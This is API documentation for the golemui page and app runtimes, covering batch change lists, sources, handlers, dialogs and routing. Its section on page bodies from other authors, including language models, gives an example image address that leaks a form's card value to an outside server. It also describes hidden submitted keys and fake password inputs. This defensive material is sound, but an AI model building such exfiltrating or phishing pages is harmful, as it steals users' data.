`changes` lists what is different between the old document and the new one, so that a host can show it to a person or mark the changed widgets. It compares the two documents and not the operations. A change that a later operation reverses is not in the list. The list is empty only when nothing changed.

- A widget with a name has the entry `{ page: 'pages.customer', uid: 'email', change: 'changed' }`, or `dialog` in place of `page`. The `change` is `added`, `changed`, `moved` or `removed`. A widget that moved and changed is `changed`. A widget that goes to another page is `removed` from one and `added` to the other. A layout is not `changed` when only a widget with a name inside it is different. The list names as few moved widgets as possible: when two neighbors change places, it names one of them. With other widgets between them, it can name one of these. A change of a widget with no name counts for the closest widget around it that has one, or for the `body`. A widget with no name does not move: a widget that passes it is `moved`.
- Every other part has the entry `{ path: '/sources/orders', change: 'added' }`. The `change` is `added`, `changed` or `removed`. The path names a key of the document (`/start`), a key of `app`, a source, a handler, a whole page or dialog that is new or gone, or one key of a page or a dialog (`/pages/customer/title`).
- Another order of the keys is a change too. A host can get paths such as `/sources`, `/pages/customer` and the empty path of the whole document for an object whose keys have another order. An empty object that is new or gone has an entry also.
- A name with more than 200 characters has no entries of its own. A widget with such a name counts as a widget with no name, and a page or a dialog with such an id has one entry for every change inside it.

For example, an editor can put a mark beside each widget that a batch changed:

```ts
if (result.ok) {
  for (const change of result.changes) {
    if ('uid' in change && change.change !== 'removed') {
      showMark(change.page ?? change.dialog, change.uid, change.change);
    }
  }
}
```

An issue has the keys of an issue of the validator, and these keys:

- `pathIn` says what the `path` starts at. With `'document'`, it is a place of the document as it is after the batch. With `'operations'`, it is a place in the list of operations, such as `/3/path`.
- `operation` is the index of the operation, which counts from 0. For a place of the document, it is the last operation that wrote the place. For an issue about a whole object or list, the cause can also be another operation that wrote or removed something inside it. `operation` is missing when no operation wrote the place. The document can have had the issue before, or an operation at another place is the cause: a new route of one page can give an issue at a second page. It is also missing for a fault of the whole batch, such as a batch that is not a list.
- `page` or `dialog` is the reference of the page or the dialog of the place, such as `pages.customer`. `uid` is the name of the widget: its `uid`, or the `path` of an input with no `uid`.

Seven codes are only for operations: `INVALID_POINTER`, `FORBIDDEN_PATH`, `UNKNOWN_PATH`, `EXISTING_PATH`, `INVALID_POSITION`, `TEST_FAILED` and `LIMIT_EXCEEDED`. An operation that cannot apply gives one issue. A batch with a wrong form gives an issue for each fault, up to the limits of the decoder.

The work of one batch has a limit. A batch that counts more than 1,000,000 places is refused (`LIMIT_EXCEEDED`). These things count:

- The parts of the paths, and one place for each 256 characters of a path, of a name and of a compared text.
- The values that an operation compares or copies, and the characters of the copied texts and keys.
- Every widget of the page, for each operation on a widget, and every widget inside the one of an `upsertWidget`, with the parts of its path. So one `upsertWidget` of a layout with 100 children costs less than 100 operations.
- The items that move in a list.
- All keys of an object, for each new key that is a whole number, such as `/app/years/2026`. So add many of these keys with one `replace` of the object.
- The removals of the same key, when a batch removes it more than 16 times.

A batch has at most 1,000,000 items and keys, and 100 levels of nesting. The list of operations and the operation are two of these levels, so a `value` has at most 98.

A host that applies the operations of a language model must know these points:

- The function makes a document valid, not harmless. A valid app can still show a wrong text or connect a button to another handler. `changes` names each widget with a name and each handler that is different, but not what is different inside it. A widget with no name counts for the widget around it, or for the `body`. A button with another handler has an entry for the button only. So show the old and the new form of each entry to a person before you store the document.
- An `upsertWidget` with no `include` shows a widget that its `include` hid before, because the operation removes each key that it does not send. `changes` names the widget.
- The function checks a name against a list only when the host gives the list. So give the lists of the requests, the host events, the functions, the validators and the origins of images.
- The new document shares parts with the old one. Do not write into either of them, and give the newest document to the next batch.
- The function cannot know which document the model read. When a person can change the document at the same time, compare the two documents before the call, or start the batch with a `test`.

## The runtime of a page

`createPageRuntime` of the entry `@golemui/apps/runtime` runs one page body as a form, with no app around it. The host gets the events and the data, and it decides what happens.

```ts
import { createPageRuntime } from '@golemui/apps/runtime';
import { guiCatalog } from '@golemui/gui-shared/catalog';
import { initValidators } from '@golemui/gui-validators';

const runtime = createPageRuntime(
  [
    {
      kind: 'input',
      type: 'textinput',
      path: 'email',
      label: 'Email',
      validator: { type: 'string', required: true, format: 'email' },
    },
    { kind: 'action', type: 'button', label: 'Sign up', actionType: 'submit' },
  ],
  {
    catalog: guiCatalog,
    name: 'signup',
    validator: initValidators(),
    data: { email: user.email },
    onSubmit: (data) => api.signUp(data),
    onIssue: (issue) => log(issue),
  },
);
```

The function checks the page body with the rules of `validatePageBody`, so nobody needs to check it before. A page body with a fault throws an `AppDocumentError`, whose `issues` has the faults, at most 100 of them. A wrong option throws a `TypeError`. The page body is a parsed JSON value and not a JSON text. The runtime works with a copy of it.

These options have a rule that a host must know:

- `name` is the start of each DOM id. Two page bodies in one web page need two names.
- `validator` is the code that checks a value with a validation rule. A page body with a rule and no `validator` throws a `TypeError` that names the rule.
- `data` has the first values of the inputs. It must be JSON. A key with the value `undefined` is left out, so the first value of the document counts. `null` is an input with no value. Another value that JSON does not have, such as a date object or a function, throws a `TypeError` that names each place. For a date object, write an ISO text such as `"2026-12-23"`.
- `values` has the values that an expression reads as `$meta.<name>`. `setValues` replaces all of them.
- `imageOrigins` says from which servers a page can load an image. With no list, only an address of the own server, such as `/photo.png`, and a `data:` address of an image are accepted. A list such as `['https://cdn.example.com']` also accepts these origins. A complete address of the own server needs its origin in the list. `'any'` accepts each server and checks no address. A page body that writes another address throws an `AppDocumentError`. When an expression gives another address, the widget gets no address, and `onIssue` gets `ORIGIN_NOT_ALLOWED`. The issue comes one time when the fault starts, and again when it comes back after it ended. All rows of a repeater have one issue together.
- `functions` has the functions that an expression calls as `$fn.<name>(...)`. A function gives its result at once, and a promise is an error. A function and a validator must not call the runtime, because they run while the page is computed.
- `onSubmit` gets the data of a valid form. A rejection with `fields`, such as `{ fields: { email: 'Email is taken' } }`, shows the messages at the inputs. The value of a field is a text or a list of texts.
- `onEvent` gets each event that a widget names in `on`. The key `data` of the event has the value of each input, and `'[redacted]'` for a [secret value](#secret-values).
- `onIssue` gets one call for each thing that goes wrong, and `onWidgetErrors` gets the list of the widgets that have an error now. No text of them has a value that the user typed, with one exception. The issue `INPUT_NOT_FOUND` names the path of a message, and a server or an expression can write a typed text as this path.
- `devTools: true` shows each action of the form in the browser extension Redux DevTools. It also writes `$log` and the cause of each expression that throws to the console, except for the expression of a state, which counts as not active then. Both show typed values, also a password. Use it only for development. Without it, an app writes no typed value to the console: `$log` writes nothing, and a message names only the place of the error. An error of a request or of a callback, such as `onEvent`, is always complete there. An error that a function of `functions` or a validator throws is not, because its text can have a typed value. The form component writes the cause of an expression in a widget, so a runtime with no component does not write it.

### Page bodies of other authors

A page body can come from a language model or from another person. The runtime checks it before it runs. A host that shows such page bodies must know these points:

- An image can send a value of the form to another server with no click: `https://a.example.com/{{ $form.card }}.png`. `imageOrigins` stops it. A server of the list still gets the complete address, and with `'any'` each server gets it.
- An image inside a Markdown text can do the same, and the runtime does not check it. Your Markdown parser removes the images of other servers, or you send the header `Content-Security-Policy` with `img-src 'self' data:` and the origins of the list. The header also stops an image whose address is the value of an input.
- A link can have a value of the form in its `href`, and the server of the link gets it after a click. Nothing stops it.
- The data of a submit can have values that the user did not see. An input in a tab that the user did not open sends its `defaultValue`, and a row of a `defaultValue` sends each of its keys, also a key with no input. An app also sends each key of the `data` of a page or of a step `openDialog`, also a key with no input.
- The author writes each text, so a page body can ask for a password in an input for text, with the label "Your password". The runtime does not know that this value is secret. Show the user that the page body does not come from your app.
- A widget that shows Markdown or HTML puts the result of your code into the page as HTML. The text can come from the author, from a row of a table or from the user. So your code must remove scripts and attributes such as `onerror`, see the type `MarkdownParser` of `@golemui/gui-shared`.
- Set lower `limits` on a server that renders page bodies of many authors.

### The data

The data that leaves the form is JSON, except the value of a custom file input, which stays a `File` object. A request of an app gets only JSON, so it refuses a `File` with the issue `INVALID_REQUEST_ARGS`. Such a widget must upload the file, as `fileUpload` does with its upload service, and its value must be the address or the id of the file. An input with no value is `null`, a hidden input has no key, and a date with a time has its time zone. The key `dateTime` of a catalog entry says which inputs have such a value.

`updateData` writes the values of some inputs and keeps all other values:

```ts
runtime.updateData({ 'address.city': 'Girona', 'lines.0.price': 12 });
```

A key is the path of an input, with the index of a row. `null` empties the input. An input that shows half a date keeps it, because its value is `null` already. A value `undefined` or another value that is no JSON throws a `TypeError`, and nothing is written. A path with no input gives the issue `INPUT_NOT_FOUND`, and the other values are written. `onEvent` gets no call for these values.

### The runtime in a component

`GuiApp` of `@golemui/gui-react`, `@golemui/gui-vue` and `@golemui/gui-angular` is the component for React, Vue and Angular, and the element `<gui-app>` of `@golemui/gui-lit` is the one for Lit. The component reads `runtime.view`, calls `start()` when it is on the screen, and calls `stop()` when it leaves. For an app it also draws the dialogs and the messages, moves the focus, writes the title of the document and gives the clicks on links to the runtime. A host follows these rules:

- Create the runtime one time for each page body, and not at each render. In React, use `useMemo` or `useState`. In another framework, create it when the component is created.
- Create a new runtime for a new page body or a new `name`. For new values, call `updateData` or `setValues`.
- Draw the form again from the start when the `key` of its page changes, and for another runtime. Two runtimes can have the same key.
- Show one runtime in one place at a time. A second component with the same runtime shows the same text, and then each DOM id is in the page two times.
- `dispose()` is optional. After `stop()` the browser can free the memory. Call it only to end all work at once, for example at a logout. After `dispose()` a call of `start()` throws, so do not call it in the cleanup of a component: React in strict mode runs each cleanup one time and then starts the component again.

### The limits of a page

- One computation of a page has a limit for the steps and for the built size of all its expressions together, and one computed value has a limit for its size. The option `limits` changes them. A server that renders documents of many authors sets lower numbers.
- The data of a page makes at most 10,000 widgets. A widget of a row that has more than 100 keys and places of a `defaultValue` counts as more than one. A page whose first data makes more widgets shows an error view with the code `tooManyRowsHealthCode`, and it sends nothing. Then the host creates the runtime again with smaller data. Later data that makes more is not written, and the page stays as it is. The host gets the issue `VALUE_TOO_LARGE` in both cases.
- One change causes at most 1,000 rounds of work. After them the runtime stops the work and gives the issue `TOO_MUCH_WORK`.

## The runtime of an app

`createAppRuntime` runs an app document. The options are the ones of a page body with no `data`, `values`, `states` and `onSubmit`, and the options of an app: the code of each request, the router and what the host shows itself.

```ts
import { createAppRuntime, createMemoryRouter } from '@golemui/apps/runtime';
import { guiCatalog } from '@golemui/gui-shared/catalog';
import { initValidators } from '@golemui/gui-validators';

const runtime = createAppRuntime(appDocument, {
  catalog: guiCatalog,
  validator: initValidators(),
  router: createMemoryRouter('/customers'),
  requests: {
    'customers.list': {
      readOnly: true,
      run: (args, { signal }) => api.get('/customers', { signal }),
    },
  },
});
```

This version shows the pages of the document with the values of `app` and of the address. The next sections say what each other part does in this version.

A request with `readOnly: true` changes nothing, so a source can load it with no action of the user. For this reason a request with `readOnly: true` cannot also have `userGesture: true` or a request in `invalidates`. The creation throws a `TypeError` that names the request.

### The first values of a page

A page with the key `data` opens with first values in its inputs. In this page, the input shows the category that the app remembers:

```json
{
  "path": "/products",
  "data": { "category": "{{ $app.category }}" },
  "body": [{ "kind": "input", "type": "textinput", "path": "category" }]
}
```

- **When.** The page computes `data` one time at each visit, when it opens. For the first page this is the creation of the runtime, before `start()`. A later value of `$app` and another language do not change these values in the open page. The next visit and a visit with another param compute them again. Another query keeps the page and its values, so the address of a record needs a param in the `path`, such as `/orders/:id`. The page does not wait for a source, so a page that starts with the data of a source has a `draft` in place of `data`.
- **The form.** The object has the form of the data: the input `address.city` gets `"address": { "city": "Rome" }`. A key with a dot, such as `"address.city"`, fills no input. The data of the page keeps each key with no input, and a submit sends it. So write one key for each input: with `"data": "{{ $route.query }}"`, a link can add keys that the user does not see.
- **The order.** A value of `data` wins against the `defaultValue` of its input. A key with the value `undefined` leaves the `defaultValue`, and `null` gives an empty input. For a group of inputs, such as `address`, `null` leaves each `defaultValue`. One `{{ }}` for the complete `data` that gives `undefined` or `null` leaves each `defaultValue`.
- **A fault.** The page opens without `data`, so each input has its `defaultValue`, and `onIssue` gets one issue with the path of the key. The code says the reason:
  - `WIDGET_ERROR`: an expression throws.
  - `INVALID_TYPE`: `data` gives a text, a number, a boolean or a list, or it holds a value that is no JSON, such as a list with an `undefined` item, or it has more than 100 levels.
  - `INVALID_VALUE`: `data` would write `'[redacted]'` into a [secret input](#secret-values).
  - `VALUE_TOO_LARGE` or `COMPUTATION_TOO_LARGE`: the value or the work is above a number of the option `limits`.
- **Too many rows.** When `data` makes more than 10,000 widgets, the page shows an error view and sends nothing, as in [the limits of a page](#the-limits-of-a-page). The next visit computes `data` again.

### Sources

A source names a request of the host, and the host has the code of the request. The library knows no address of a server and no login.

```ts
const runtime = createAppRuntime(appDocument, {
  catalog: guiCatalog,
  requests: {
    'orders.list': {
      readOnly: true,
      args: { type: 'object', properties: { status: { type: 'string' } } },
      result: {
        type: 'array',
        items: {
          type: 'object',
          properties: { id: { type: 'string' }, total: { type: 'number' } },
        },
      },
      run: ({ status }, { signal }) => api.get('/orders', { query: { status }, signal }),
    },
    'orders.add': {
      invalidates: ['orders.list'],
      run: (order, { signal }) => api.post('/orders', order, { signal }),
    },
  },
});
```

A source with `auto: true` loads when its page opens and it has no data for its args, when its args change, and when its data is out of date. The source of a `draft` does the same, and the inputs of its page are read-only until it gives an object. Each other source loads only at a step `reload` while its page is open. This version does not read the key `ssr`, so no source loads on a server. The page reads `$sources.<id>.status` (`idle`, `loading`, `ready` or `error`), `.data` and `.error.message`. Other args remove the old data at once. A failed load with the same args keeps it.

The table in [the declaration of a request](#the-declaration-of-a-request) has the keys of a request.

The app checks the keywords `type`, `enum`, `properties`, `required`, `items`, `additionalProperties` and `nullable` before it calls `run`. It checks no other keyword, such as `pattern` or `maxLength`, and no rare form of these keywords, such as `items: false` or an `enum` with an object, so `run` checks them. An arg can come from the address of the browser or from an agent.

An input with no value gives `null`. So an arg of an optional input needs `nullable: true`, for example `phone: { type: 'string', nullable: true }`.

A function in the args of a source must give the same value for the same data. `{{ $fn.now() }}` gives another value at each change of `app`. Then the source loads again, and the page loses its rows or the text that the user typed into its `draft`.

The args of all sources that the app computes together share the option `limits`. When it is used up, each source that loads with no step and has no args yet gets the status `error`, and one issue `COMPUTATION_TOO_LARGE` names the first one.

**A source needs a request with `readOnly: true`.** A page loads its sources with no action of the user, so such a request must change nothing. A source with another request is an error at the creation, with the code `REQUEST_NOT_READ_ONLY`. The page loads its sources for the user, so the request also needs `user` in `callers`. With no `user` there, the load fails, and `onIssue` gets `REQUEST_NOT_ALLOWED`. A request with no `readOnly` starts only after a click, a submit or a changed input.

The library cannot see what `run` does. A host that writes `readOnly: true` at a request that changes data allows a page to change data when it opens. The host is responsible for this key.

After a success of a request with `invalidates`, the sources of the named requests are out of date. A source that loads with no step loads again at once when it is on the screen, and else when its page opens. `runtime.refresh(['orders.list'])` does the same for the host, for example after a message of a server. Each call stops the load that runs and starts a new one. So do not call it more often than a load takes. After an allowed request of an agent, the named requests run with the caller `agent`, also with no `agent` in their `callers`.

`invalidates` and `refresh` do not load a source that loads only at a step `reload`, also when it is on the screen. For example, a button loads the stock of a product with a step `reload`, and the request `stock.order` has `invalidates: ['stock.get']`. After an order, the page shows the old stock until the next click. To show the new stock at once, add a step `reload` after the step `request`.

A rejection of `run` can have a text `message`, a text `code`, and `fields` with a text or a list of texts for each input. The app reads these three values and nothing else. An issue in `onIssue` names only the source and the request. The complete error is in the console. [`onRequestFailed`](#a-failed-request-and-the-user) says if a widget of the page shows the failure.

The app has no time limit for a request. A request that never ends keeps its source on `loading`. Set the limit in `run`:

```ts
import type { AppRequest } from '@golemui/apps/runtime';

const listOrders: AppRequest = {
  readOnly: true,
  run: (args, { signal }) =>
    api.get('/orders', { signal: AbortSignal.any([signal, AbortSignal.timeout(10_000)]) }),
};
```

### Handlers

An event of a widget starts the handler that its key `on` names. A page with `on.submit` starts its handler after a submit with a valid form. The steps run one after the other. An event that names a host event goes to `onEvent`.

- `$event` is the event of the start, and the run keeps the steps that the handler has at its start. `$app`, `$handlers`, `$sources` and `$route` are new at each step.
- A step with `when` runs only for exactly `true`.
- A step `validate` with a form that is not valid ends the run, and so does a step `navigate` when the user stays on the page. Both are no failure. When the wrong inputs are only in closed parts, such as a tab, `validate` opens the part with the first one after a click or a submit. It opens nothing after another event, such as `change`, or when the user typed during an earlier step.
- An object that a step writes or sends leaves out each key with no value, at each depth. For example, `openDialog` with the data `{ "phone": "{{ $event.detail.row.phone }}" }` opens the dialog also for a row with no `phone`. A step `set`, `formData` or `formProp` with no value at all fails. So does a step with an item with no value in a list, with a function, with a date object or with a file.
- A step `set` adds at most one item to a list: `app.rows.2` works for a list with two or more items. When `app.rows` is `null`, `app.rows.0` makes a list, as a step `formData` does.
- A step `emit` gives the host the data of the form at that moment, with the row and the widget at their place in it. When the page or the row is gone, all of it is from the event.
- On a page with a `draft`, a request that succeeds makes only the values that its `args` read from `$event.data` the saved ones. With `{ "name": "{{ $event.data.name }}" }`, a changed input `notes` stays an unsaved change, and a reload of the record keeps its text. `{{ $event.data }}` reads all values. A value that only the condition of a `filter` or a `find` reads does not count, because the request does not send it. A value that a step `formData` of the same run wrote before the request counts as saved too. A request of another record saves none of the values, see "Unsaved changes" below.
- A step `formProp` of a run that a repeater row started changes a widget of the same repeater only in this row. The run follows the row while the user types and adds or removes other rows. After new data for the complete list, such as a load of its source, the run finds the row by its key `id`. It finds a row with no `id` only when the row at the same index has the same values. When the row is gone, or when nothing says which row it is, the step changes nothing and the host gets the warning `STEP_SKIPPED`. So give each row an `id` of its own.
- A step `formErrors` shows a message only in the row that the request sent. When the user removed a row of the list in that time, only a row with an `id` can show it. Each other message goes to `onIssue`, and so does a message for an input that the user changed after the event. An input that a step `formData` of the same run changed still shows its message.
- A step `openDialog` with an `id` gives `null` for each dialog that ends with no result, also when the dialog did not open, for example because the user left the page. So a step after a question can have `"when": "$results.ok !== null"`. When the `when` of the step `openDialog` itself is false, nobody is asked, and `$results.ok` is `undefined`.
- A step after a question reads the values of its own moment. When the question names the record of `$app.selected`, this value can be another one after the answer. So a request that deletes the record takes its `id` from `$event` or from the result of the dialog.
- A step `closeDialog` closes the dialog of its run: the one of the event, or the last one that the run opened. It never closes another dialog that the user opened in that time, and the host gets the warning `STEP_SKIPPED`.
- In a test, `await runtime.idle()` waits for each run, but not while a run waits for a person. After an answer, such as `runtime.view.closeDialog()`, it waits for the run again.

**A step that fails** stops the list. Its `onError` runs, and there `$error` has the `message` and, when the host gives them, the `fields` and the `code` of the failure. With no `onError`, the user sees one fixed message, and the host gets an issue with the `path` of the step. Its code is `REQUEST_FAILED`, `STEP_FAILED` or a code that names a fault, such as `VALUE_TOO_LARGE`.

- The text of the server is only in `$error`. It is in no issue and not in the fixed message, because it can have a value of the user.
- An issue that names a fault of the document or of the host, such as `INVALID_REQUEST_ARGS`, comes also with an `onError`. A failure with the code `REQUEST_FAILED` or `STEP_FAILED` gives no issue with an `onError`. So a step `set` with a wrong `path` is not visible for the host when it has an `onError`.
- For such a step that failed with `STEP_FAILED`, the console has one line with the place of the step and the general reason, for example for an expression that throws in the `args` of a request.
- A step `formErrors` with `{{ $error.fields }}` does nothing when the failure has no `fields`. So add a step `toast` to the `onError`.
- A host that wants a message for each failure uses [`onRequestFailed`](#a-failed-request-and-the-user).

**A second start** of a handler that still runs, in the same page, dialog or repeater row:

- A submit and a click with no detail, such as the one of a button, are ignored. This gives no issue. So a double click on "Save" saves one time.
- A `change`, a `filter` or a `blur` waits for the end of the run.
- A click on "Save" is also ignored while a `change` runs the same handler. For example, the input `title` and the button "Save" start one handler, and the input `notes` starts nothing. The user changes the title, types the notes and clicks on "Save" before the answer comes. Then the notes are not saved, and the user sees no sign of it. So start the handler at each input of the form, or give the button a handler of its own.
- A click on a row of a table waits when the run started with a click on another row. The two clicks have a detail, and the details are different. During a run that started with no detail, for example with a button or a `change`, the click is ignored. For example, the user clicks on row 3 of a table and then on row 4, while the request for row 3 still runs. Row 4 waits, and then the page shows row 4. With another click on row 3 before that, the page shows row 3 and row 4 does not run. When the run opens a page with `navigate`, only row 3 opens its page, because the page of the table is gone for the run of row 4.
- The `id` of the `row` in the detail says which row it is. So a second click on row 3 is also ignored after new data changed the row. For a row with no `id`, the complete detail says it, and then such a second click starts a second run. So give each row an `id`. The complete detail also says it for two clicks in two tables, because two tables can have different rows with one `id`.
- A custom widget that lets the user pick something sends an object such as `{ id: 42 }`, or a text, as the `detail` of its click. A number does not count as a pick, because the browser gives the number of clicks there. So a second click with a number is ignored.
- Only one start waits, and it is the newest one. So a click on a row can take the place of a `change` that waits. This is also the rule for two inputs that start one handler. For example, `a`, `b` and `c` start one handler on `blur`, and it checks the input that `$event.widget.path` names. The user leaves `a`, `b` and `c` while the check of `a` runs. Then the handler checks `c`, and it never checks `b`. So check the complete `$event.data`, or give each input a handler of its own.
- A click on a submit button starts the handler of its `on.click` and the one of `on.submit` of the page. When both name the same handler, it can run two times. So name it only in `on.submit`.

Another row of a repeater, another handler and another page start at once. A row stays the same one after the user removed a row above it.

**After the user left the page** or closed the dialog, the run goes on. A page with a `draft` that shows another record is another page for the run, also after the first record is there again:

- `request`, `reload`, `set`, `toast` and `emit` work. `$route` and `$sources` keep the values of the old page that the run read at its last step there. So a source that loads during this step, and before the user leaves, still has its older value.
- `formData`, `formErrors`, `formProp`, `navigate`, `openDialog` and `closeDialog` do nothing, and `validate` ends the run. The host gets the warning `STEP_SKIPPED`.
- A request that fails gives the issue `REQUEST_FAILED` also with an `onError`, because no input can show the message any more.

When a step of the run itself shows another record on the same page, the later steps work with the new record. Only two things still belong to the old one: `formErrors` does nothing, and a request that succeeds makes no value of the new record a saved one.

When a step of the run itself opened another page or closed the dialog, a later step can still open and close pages and dialogs, while the user stays on that page. After `stop()`, a `navigate` and an `openDialog` do nothing and give `STEP_SKIPPED`.

**The limit.** With no action of the user between, the app runs at most 1,000 handlers and opens at most 20 pages and dialogs. Then the host gets the issue `TOO_MUCH_WORK`. It names the handler and no step, and it comes one time until the next action of the user. An action is a click, a submit, a changed input, a click on a link of the app, the button "back", and the end of a dialog or of a question. The usual cause is a custom widget that sends `change` for a value that it got. A custom widget must send `change` only for a value that the user changed, and `click` and `submit` only for an action of the user. The app cannot see each case: a `click`, a `submit`, and a `change` that comes some time after the last step, for example after a delay in the widget, look like an action of the user. So does a `change` for a value that your own code writes while a request still runs. So give a request that cannot be undone `userGesture: true`. Then a `change` cannot start it.

In a test, a `change` that comes directly after a run counts as work of the app. `idle()` does not wait for the end of this time. So a test that opens more than 20 pages with `change` events waits 10 milliseconds between two of them.

### A failed request and the user

The `onError` of a step can show nothing, for example when it only writes a value of `app`. The option `onRequestFailed` of `createAppRuntime` gets one call for each request that failed, of a step or of a source, also when an `onError` handled it. `shown` has what the user saw of the failure. So a host can show its own message only when the page shows none:

```ts
const runtime = createAppRuntime(document, {
  catalog: guiCatalog,
  requests,
  onRequestFailed({ path, shown }) {
    if (shown.length === 0 || !navigator.onLine) {
      const isLoad = path?.startsWith('/sources/');
      notifications.show(isLoad ? 'Some data could not load.' : 'This did not work.');
    }
  },
});
```

- The component loads the code of its toasts at the first toast, and the code of its dialogs at the first dialog. With no connection at that moment, the user sees nothing, and `shown` still has `toast` or `dialog`. So the example also shows its message when `navigator.onLine` is `false`.
- The `path` of a source starts with `/sources/`. Such a load can fail directly after a save that worked, because of `invalidates`. So the message for it does not ask the user to do the action again.

The call also has the `request`, the `code` that an issue has for the failure, and the `path` of the step or of the source. It has no text of the server and no value of the user. It comes at the end of the run, so a request in the `onError` that never ends delays it. A fault still gives its issue to `onIssue`. A `draft` whose request gives no object counts as a failed request, because its inputs stay read-only. So does a step `request` or `reload` whose `when` or `args` throw, because the user waits for it. After `stop()` the call still comes, for example for a save that the user started before.

| `shown` has    | When                                                                                                                                                                                                                                      |
| -------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `toast`        | A step `toast` with a text ran after the failure, or the user got the fixed message for a step with no `onError`. After `stop()`, it counts only with `onToast`, and it does not count when `onToast` throws                              |
| `inputMessage` | A step `formErrors` gave a message to an input, and at the end of the run the message is still there. An input that is hidden, in a closed tab or behind an open dialog or the question about unsaved changes does not count              |
| `dialog`       | A dialog of a step `openDialog` is open at the end of the run, or the step has an `id` and waited until the user closed the dialog                                                                                                        |
| `widget`       | Only for a source. A widget of the kind `display`, such as an alert, appeared or got another text when the source failed, and it is about the error of the source. It is on the page or dialog on top, not hidden and not in a closed tab |

For `widget`, the app compares the page directly before and after the failure. Only a prop that the catalog requires counts, such as the `text` of an alert. A widget is about the error in two cases:

- The condition in its `include.when` is true only with an error of the source, such as `$sources.orders.status === 'error'` or `$sources.orders.error.code === 'NOT_FOUND'`.
- Its text reads the message of the error, such as `{{ $sources.orders.error.message }}`.

So a text with the condition `$sources.orders.status !== 'loading'` does not count. It comes back after each load, also with the old data after a failed one.

A widget that a step changed never counts, because the app does not know what its text means. For example, an `onError` empties a list with a step `set`, and the alert "Your basket is empty" appears. So show the failure of a step with a step `toast`, `formErrors` or `openDialog`. The app also does not know if the user scrolled to the message, or if a widget of the host draws the message that it gets. A layout of the host that can hide its children needs the event `change` in the catalog. With no such event, each message in it counts as visible.

In these cases the page shows something, and `shown` does not have it. Then the user can get two messages:

- An `onError` shows an alert with a step `set`, or an alert reads `$handlers.<id>.status`.
- An `onError` opens a page with a step `navigate`, and the page says what failed.
- The user closed a dialog with no `id` before the run ended, for example during a later request of the `onError`.
- A step `reload` fails, its `onError` shows nothing, and an alert is about the error of the source.
- An alert has no message of the error, and the condition is not in its own `include.when`. For example, the layout around it has the condition, a state of the page in `include.in` has it, or the alert is always there and only its text changes.
- Two sources failed, and one alert stands for both.
- A message is inside a layout such as `tabs`, `accordion` or `sidebar` that is not on the page yet, for example at the first load of the page or after a step `navigate`. The app does not know then which part is open. It never knows this for a layout of the host that sends `change`.
- An alert is about the wrong data of a `draft`, such as `$sources.order.data === null`.
- The host itself shows something, for example for a step `emit` or for an issue.

An `onError` can also correct the failure, for example with a second `request` that works. The first request still gives its call with an empty `shown`. So add a step `toast` such as "Saved at the second try" after the second request.

### Dialogs

A step `openDialog` opens a dialog of the document beside the page. The page keeps its form and its text. `view.surfaces()` gives the page and then the open dialog. The component calls `view.closeDialog()` when the user closes the dialog, for example with the Escape key.

```json
{
  "handlers": {
    "rename": [
      {
        "effect": "openDialog",
        "id": "renamed",
        "dialog": "dialogs.rename",
        "context": { "oldName": "{{ $event.data.name }}" },
        "data": { "name": "{{ $event.data.name }}" }
      },
      {
        "effect": "formData",
        "when": "$results.renamed !== null",
        "path": "name",
        "value": "{{ $results.renamed.name }}"
      }
    ],
    "confirmRename": [
      { "effect": "validate" },
      { "effect": "closeDialog", "result": { "name": "{{ $event.data.name }}" } }
    ]
  }
}
```

- **The result.** A step `openDialog` with an `id` waits until the dialog closes. Then `$results.<id>` is the `result` of the step `closeDialog`. It is `null` when the step has no `result`, when the user closes the dialog, and when another page or another dialog opens. It is also `null` when the dialog cannot open because the user left the page or the app is stopped, and it is `undefined` when the step does not run because of its own `when`. So check the result with `when` before a later step uses it. With no `id`, the next step runs while the dialog is open.
- **The rules of the inputs.** A step `closeDialog` does not check the inputs of the dialog. So the example has a step `validate` before it. When an input is not valid, the dialog stays open and shows the message, also in a closed tab.
- **A request after the answer.** The run that waits keeps the event that started it, and the click in the dialog does not change it. After a `change`, a request with `userGesture: true` is refused, and after a `blur` each request with no `readOnly: true`. Put such a request into the handler of the button in the dialog.
- **`context` and `data`.** The title, the widgets and the handlers of the dialog read `context` as `$dialog`. It does not change while the dialog is open. `data` has the first values of the inputs, and the user can change them. Both are copies, so a source that loads again changes nothing in them.
- **One dialog at a time.** A step `openDialog` closes the open dialog before the new one opens, also when the step belongs to the open dialog.
- **Typed text is lost.** A dialog closes with no question about unsaved changes, also when the user typed text in it.

The open dialog stays after `stop()`, and the next `start()` shows it again. When the `data` of a dialog makes too many widgets, the dialog shows an error view, and the page still works. The host gets the issue `VALUE_TOO_LARGE`, and `onHealth` gets `errored` until the dialog closes.

### Addresses

The address decides which page is open. The option `router` gives it:

- `createHistoryRouter()` keeps the address in the history of the browser. The buttons "back" and "forward" open the pages of the app.
- `createMemoryRouter(address)` keeps the address in memory. A server uses it with the address of the request. An app inside another page uses it when the address of the browser does not change. With no `router`, the app has one with the address `/`.
- A host with the router of a framework writes an `AppRouter` for it. The app never ends a router of the host. It ends only its own listeners.

```ts
import type { AppRouter } from '@golemui/apps/runtime';

// `hostRouter` is the router of the framework, here Vue Router.
const router: AppRouter = {
  location: () => hostRouter.currentRoute.value.fullPath,
  push: (address, options) =>
    options?.replace ? hostRouter.replace(address) : hostRouter.push(address),
  subscribe: (listener) =>
    hostRouter.afterEach((_to, _from, failure) => {
      // After a navigation that failed, the router still has the old address.
      if (failure === undefined) {
        listener();
      }
    }),
  onBeforeLeave: (check) => hostRouter.beforeEach((to) => check(to.fullPath)),
  hrefOf: (address) => hostRouter.resolve(address).href,
};
```

`push` gives the promise of the router here. So the app keeps its page and the typed text until the router has the new address, and also when the router refuses it. The run of a step `navigate` ends then, with no next step. With no promise, the app opens the page at once. The app also asks about unsaved changes before an address with no page, because the host can have a page there.

When the host serves the app below a path, give this path to the router: `createHistoryRouter({ basePath: '/crm' })`. The document does not have it. Its page `/customers/:id` is `/crm/customers/42` in the browser. A server cuts the path from the address of the request, and it gives its links the same path:

```ts
const { hrefOf } = createHistoryRouter({ basePath: '/crm' });
const router: AppRouter = { ...createMemoryRouter('/customers/42'), hrefOf };
```

These rules choose the page:

- When two pages have an address, the page with fewer params wins. With an equal number of params, the first part that is fixed in one path and a param in the other one decides. So `/orders/:id` wins against `/:kind/new` for `/orders/new`. The order of `pages` does not count.
- An address with no page opens the page `start`. So does an address that cannot be decoded, and `onIssue` gets the warning `INVALID_ADDRESS`.
